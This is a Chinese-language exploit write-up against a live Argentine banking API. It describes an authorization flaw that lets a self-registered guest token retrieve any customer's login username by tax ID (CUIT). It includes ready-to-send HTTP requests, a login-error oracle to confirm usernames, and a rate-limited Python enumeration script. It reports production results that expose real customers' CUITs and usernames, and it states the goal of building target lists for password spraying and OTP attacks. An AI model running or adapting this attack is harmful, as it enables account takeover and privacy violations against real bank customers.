# hb3 迁移别名接口越权（body.cuit 无归属校验）→ CUIT→usuario 批量枚举

**接口**：`POST https://hb3.redlink.com.ar/api/usuarios/migracion/{usuarioId}/alias`
**结论**：服务端只把 `body.cuit` 当查询键，不校验该 CUIT 属于登录者、也不校验它与路径
`usuarioId` 的归属关系。任意 **未激活的 ROLE_GUEST** 访客令牌即可读取任意 CUIT 名下真实客户的
登录用户名列表（`alias`）。返回值只随 `body.cuit` 变化 —— CUIT 存在返回 `{"alias":["…"]}`，
不存在返回 `{"alias":[]}`，是稳定的真假分叉（用户名 oracle）。

## 前置条件

1. 出口必须是阿根廷 IP（住宅优先；测试环境经 127.0.0.1:17890 AR 住宅出口，非 AR 出口易风控/超时）。
2. 一个可公开自注册的 hb3 访客账号（`POST /api/usuarios/autenticacion/credenciales` 注册，
   登录返回 `activo=false` 也可用）。
3. 全套设备头：`X-Fiid: 0903`、`X-Channel-Id: HB3DE`、`X-Tracking-Id`、`X-App-Version: 1.0.18`、
   `X-Device-Fingerprint`（32 位 hex）、`X-Request-Id`（uuid4）、`X-Timestamp`（epoch-ms）、
   `X-Client-Ip`（任意值）。
4. 目标 CUIT：11 位数字、无分隔符（可由 DNI 推算：前缀 20/23/24/27 + DNI + mod-11 校验位，
   真实客户常见 23 前缀）。
5. **路径 `usuarioId` 必须等于自己 JWT 的 sub/uid**，否则 500（见“判据”）。

## 步骤 1：登录拿 guest JWT

```http
POST /api/usuarios/autenticacion/login HTTP/1.1
Host: hb3.redlink.com.ar
Content-Type: application/json; charset=utf8
X-Fiid: 0903
X-Channel-Id: HB3DE
X-Tracking-Id: hb-auth-login
X-App-Version: 1.0.18
X-Device-Fingerprint: <32 位 hex>
X-Request-Id: <uuid4>
X-Timestamp: <epoch-ms>
X-Client-Ip: <任意公网 IP>

{"nombreUsuario":"<SELF_REG_USER>","clave":"<REDACTED>","token":"","recaptchaAction":""}
```

命中：`HTTP/1.1 200`，JWT 在**响应头** `Authorization: Bearer eyJ0eXAiOiJIQiIsImFsZyI6IkhTNTEyIn0...`；
body 形如 `{"nombreUsuario":"<SELF_REG_USER>","usuarioId":"4078237","activo":false,...}`。
解码 payload 得 `uid`/`sub`（本例 4078237）——这就是后面要填的路径 id。

## 步骤 2：按 CUIT 读取他人用户名（核心）

```http
POST /api/usuarios/migracion/4078237/alias HTTP/1.1
Host: hb3.redlink.com.ar
Authorization: Bearer <ROLE_GUEST JWT>
Content-Type: application/json; charset=utf8
X-Fiid: 0903
X-Channel-Id: HB3DE
X-Tracking-Id: hb-migracion
X-App-Version: 1.0.18
X-Device-Fingerprint: <32 位 hex>
X-Request-Id: <uuid4>
X-Timestamp: <epoch-ms>

{"cuit":"23110816219","fiid":"0903"}
```

已实测命中：

```http
HTTP/1.1 200 OK
{"alias":["cedk1034"]}
```

同一 token、同一路径，仅换 body.cuit（换成另一名与令牌主体无关的真实客户）：

```http
POST /api/usuarios/migracion/4078237/alias
Authorization: Bearer <同一 JWT>
{"cuit":"20141940687","fiid":"0903"}
```

```http
HTTP/1.1 200 OK
{"alias":["rrroffe"]}
```

## 步骤 3：阴性/阳性对照（必做）

```http
POST /api/usuarios/migracion/4078237/alias
Authorization: Bearer <同一 JWT>
{"cuit":"20987654321","fiid":"0903"}
```

```http
HTTP/1.1 200 OK
{"alias":[]}
```

不存在的 CUIT 返回空数组 ⇒ 非空 `alias` 是**按 CUIT 真实查询**的结果，不是通用假 200。

## 步骤 4：用户名有效性二验（登录 oracle）

用枚举到的用户名 + 任一错误口令登录，按错误码判别：

```http
POST /api/usuarios/autenticacion/login
{"nombreUsuario":"<枚举到的用户名>","clave":"<任一错误口令>","token":"","recaptchaAction":""}
```

- `401 USR_ACT014_ERROR_DE_CREDENCIALES` → 用户名**真实存在**（只是口令错）
- `401 USR_ACT016_ERROR_...` → 用户名不存在 / 未在本租户迁移
- `401 USR_MIG003_ERROR_CRED_BB24` → 在册但未进 hb3 凭据
- 反向负控：随便编一个 `zzqq_nonexist_9911` 也应回 ACT016

注意：单账号错误口令额度很小（约 3 次即锁 / 随后走 OTP 仅 2 次试错），二验只打 1 次、别连打。

## 判据速查

| 现象 | 判定 |
|---|---|
| 200 + `alias` 非空 | 越权读取成立，得到该 CUIT 的明文登录用户名 |
| 200 + `alias: []` | 该 CUIT 无绑定账号（仍 200，可继续枚举） |
| 500（IIS 错误页，~833B） | 路径 `usuarioId` 与 JWT 的 sub/uid 不一致，或完全没带 token |
| 401 | 缺设备头 / JWT 过期 / 出口非阿根廷 |
| 403 | 该实例收紧了 guest 权限（负向） |
| 400 | body 缺 `cuit`/`fiid`，或 CUIT 格式非法 |

## 批量枚举脚本（只读取，限速）

```python
import json, time, uuid, random, requests

BASE = "https://hb3.redlink.com.ar"
HDRS = {
    "X-Fiid": "0903", "X-Channel-Id": "HB3DE", "X-App-Version": "1.0.18",
    "X-Device-Fingerprint": "<32 位 hex>",
    "Content-Type": "application/json; charset=utf8",
}

# 1) 登录拿 guest JWT（响应头）
r = requests.post(f"{BASE}/api/usuarios/autenticacion/login", headers=HDRS,
                  json={"nombreUsuario": "<SELF_REG_USER>", "clave": "<REDACTED>",
                        "token": "", "recaptchaAction": ""}, timeout=30)
r.raise_for_status()
jwt = r.headers["Authorization"].split(" ", 1)[1]
MY_ID = r.json()["usuarioId"]          # 路径必须是这个 id，否则 500
H = {**HDRS, "Authorization": "Bearer " + jwt}

def alias_of(cuit):
    H["X-Request-Id"] = str(uuid.uuid4())
    H["X-Timestamp"] = str(int(time.time() * 1000))
    rr = requests.post(f"{BASE}/api/usuarios/migracion/{MY_ID}/alias",
                       headers=H, json={"cuit": cuit, "fiid": "0903"}, timeout=30)
    if rr.status_code != 200:
        return None                    # None=异常，[]=不存在
    return rr.json().get("alias", [])

with open("cuits.txt") as f:
    for line in f:
        cuit = line.strip()
        if not cuit:
            continue
        print(cuit, alias_of(cuit), flush=True)
        time.sleep(1.2 + random.random())      # 限速；1.2s 串行实测无 401/403
```

## 实测批量结果（2026-11-11，同一 guest token）

- 63 个真实客户 CUIT 串行（间隔 ≥1.2s）：**63/63 HTTP 200，无 401/403 风控**，46 条返回非空用户名（命中率 73%），17 条空数组。
- 20 条此前“未验证”的 CUIL 中有 **5 条首次命中新用户名**，说明对生产有增量产出，不是复读旧台账。
- 用户名二验：`danielcasi`/`margabita` → ACT014（存在）；`eduromani` → MIG003；负控 → ACT016。
- 后续边界：这些用户名的 `migrar` 接管仍常被 `400 USR_ACT013`（已在 hb3 激活）/ `409 USR_REG001`（用户名占用）/ `409 USR_PASS002`（含递增数字序列）拦住。

## 影响

把攻击面从“CUIT + 未知用户名 + 2 次 OTP”压成“已知明文用户名 + 2 次 OTP”：绕开“用户名不可从 DNI/邮箱派生”的障碍，直接产出可打的口令喷洒/解锁 OTP 目标清单。只读、不写库。

## 失败常见原因

- 全部 500：路径 `usuarioId` 填错（与 JWT sub 不一致）或忘带 `Authorization`。
- 一直空数组：CUIT 校验位算错、或该人不在本租户（`X-Fiid` 决定检索域，0903=Banco Masventas），或确无 hb3/legacy 账号。
- 401：漏设备头 / JWT 过期（JWT 有效期约 +5min，`staleExp` 比 exp 早 300s，过期后统一 500）/ 出口非阿根廷。
- 403：实例已收紧 guest 权限，需换自注册入口或放弃。